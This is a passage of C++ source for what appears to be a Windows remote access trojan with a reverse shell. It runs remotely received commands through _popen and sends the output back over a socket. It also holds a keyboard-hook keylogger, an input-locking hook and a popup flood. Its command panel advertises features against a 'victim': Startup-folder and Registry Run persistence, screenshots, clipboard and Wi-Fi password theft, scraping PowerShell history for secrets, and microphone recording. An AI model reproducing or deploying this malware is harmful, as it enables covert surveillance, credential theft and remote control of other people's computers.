            if (freq < 37 || freq > 32767 || ms <= 0 || ms > 10000 || count <= 0 || count > 100) {
                string rangeErr = "[-] out of range: freq 37-32767, ms 1-10000, count 1-100\r\n";
                send(sock, rangeErr.c_str(), rangeErr.length(), 0);
                send(sock, prompt.c_str(), prompt.length(), 0);
                continue;
            }

            string startMsg = "[+] beeping " + to_string(count) + "x at " + to_string(freq) + "Hz for " + to_string(ms) + "ms\r\n";
            send(sock, startMsg.c_str(), startMsg.length(), 0);
            send(sock, prompt.c_str(), prompt.length(), 0);

            std::thread([freq, ms, count]() {
                for (int i = 0; i < count; i++) {
                    Beep(freq, ms);
                }
            }).detach();

            continue;
        }

        FILE* pipe = _popen(commandBuffer, "r");
        if (pipe != NULL) {
            char outputBuffer[1024];

            while (fgets(outputBuffer, sizeof(outputBuffer), pipe) != NULL) {
                send(sock, outputBuffer, strlen(outputBuffer), 0);
            }

            _pclose(pipe);
            
            string prompt = returnPrompt();
            send(sock, prompt.c_str(), prompt.length(), 0);
        }

    }

    closesocket(sock);
    WSACleanup();
    return 0;
}

void messagesFlood(string msg, int count) {
    int screenWidth = GetSystemMetrics(SM_CXSCREEN);
    int screenHeight = GetSystemMetrics(SM_CYSCREEN);

    std::random_device rd;
    std::mt19937 gen(rd());
    std::uniform_int_distribution<> distX(0, screenWidth);
    std::uniform_int_distribution<> distY(0, screenHeight);

    for (int i = 0; i < count; i++) {
        
        int randomX = distX(gen);
        int randomY = distY(gen);

        string uniqueTitle = "Error_" + to_string(i);

        std::thread boxThread([msg, uniqueTitle]() {
            MessageBoxA(NULL, msg.c_str(), uniqueTitle.c_str(), MB_OK);
        });

        boxThread.detach();

        std::this_thread::sleep_for(std::chrono::milliseconds(10));

        HWND hwnd = FindWindowA(NULL, uniqueTitle.c_str());

        if (hwnd != NULL) {
            SetWindowPos(hwnd, NULL, randomX, randomY, 0, 0, SWP_NOSIZE | SWP_NOZORDER | SWP_SHOWWINDOW);
        }
    }
}

LRESULT CALLBACK KeylogProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vk = k->vkCode;

        if (vk == VK_RETURN) {
            gKeylogBuffer += "\n";
        } else if (vk == VK_SPACE) {
            gKeylogBuffer += " ";
        } else if (vk == VK_TAB) {
            gKeylogBuffer += "[TAB]";
        } else if (vk == VK_BACK) {
            gKeylogBuffer += "[BACKSPACE]";
        } else if (vk == VK_ESCAPE) {
            gKeylogBuffer += "[ESC]";
        } else {
            UINT ch = MapVirtualKeyA(vk, MAPVK_VK_TO_CHAR);
            if (ch >= 32 && ch < 127) {
                char c = (char)ch;
                if (c >= 'A' && c <= 'Z') {
                    bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                    bool caps  = (GetKeyState(VK_CAPITAL) & 1) != 0;
                    if (!(shift ^ caps)) c = char(c - 'A' + 'a');
                }
                gKeylogBuffer += c;
            }
        }
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

string returnCommandPannel() {
    string red = "\033[1;31m";
    string green = "\033[1;32m";
    string yellow = "\033[1;33m";
    string blue = "\033[1;34m";
    string cyan = "\033[1;36m";
    string reset = "\033[0m";
    
    string banner = "\r\n";
    banner += cyan + "-------------------------------------------------------\r\n";
    banner += blue + "       [ COMMAND PANEL ]\r\n";
    banner += cyan + "-------------------------------------------------------\r\n";

    auto addRow = [&](const string& cmd, const string& desc) {
        std::ostringstream ss;
        ss << " " << std::left << std::setw(22) << cmd << " | " << desc << "\r\n";
        banner += reset + ss.str();
    };

    addRow("COMMAND", "DESCRIPTION");
    banner += cyan + "-------------------------------------------------------\r\n";
    addRow("sysinfo", "Gather victim system information");
    addRow("persist", "Copy agent to Startup folder");
    addRow("popup <msg>", "Spawn a MessageBox on victim");
    addRow("popflood <msg> <count>", "Flood the screen with popups");
    addRow("download <url> <path>", "Download a remote file to disk");
    addRow("screenshot <path>", "Capture victim screen as BMP");
    addRow("getclipboard", "Get current clipboard of target user");
    addRow("kill <pid>", "Kill process on target by PID");
    addRow("rg_persist", "Add Registry Run key persistence");
    addRow("wifi", "List saved Wi-Fi SSIDs + passwords");
    addRow("histenum", "List keywords (.env/passwd...) from PS history");
    addRow("getip", "List all IP interfaces on the target machine");
    addRow("wallpaper <path>", "set wallpaper on target machine");
    addRow("record <sec>", "record mic audio for x sec and save it to a .wav");
    addRow("lockkeys <sec>", "lock all user's key input for x sec");
    addRow("proc", "list all current running processes with their owners");
    addRow("keylogger <sec>", "log and list all user input done in x seconds");
    addRow("openurl <url>", "launch a custom url on user's default browser");
    addRow("monitoroff", "turn user's screen blank until user input");
    addRow("beep <freq> <ms> <count>", "make a beep sound for a certain time and freq");
    addRow("show cmd", "List this command panel");
    addRow("exit", "Terminate the connection");
    banner += cyan + "-------------------------------------------------------\r\n";
    banner += yellow + "[!] also acts as a regular reverse shell\r\n";
    banner += cyan + "=======================================================\r\n\r\n" + reset;

    return banner;
}

string returnPrompt() {
    char cwd[1024];
    GetCurrentDirectoryA(sizeof(cwd), cwd);
    return string(cwd) + "> ";
}

string toLower(string s) {
    for (char& c : s) c = (char)std::tolower((unsigned char)c);
    return s;
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN ||
            wParam == WM_KEYUP   || wParam == WM_SYSKEYUP) {
            return 1; 
        }
    }
    return CallNextHookEx(NULL, nCode, wParam, lParam);
}
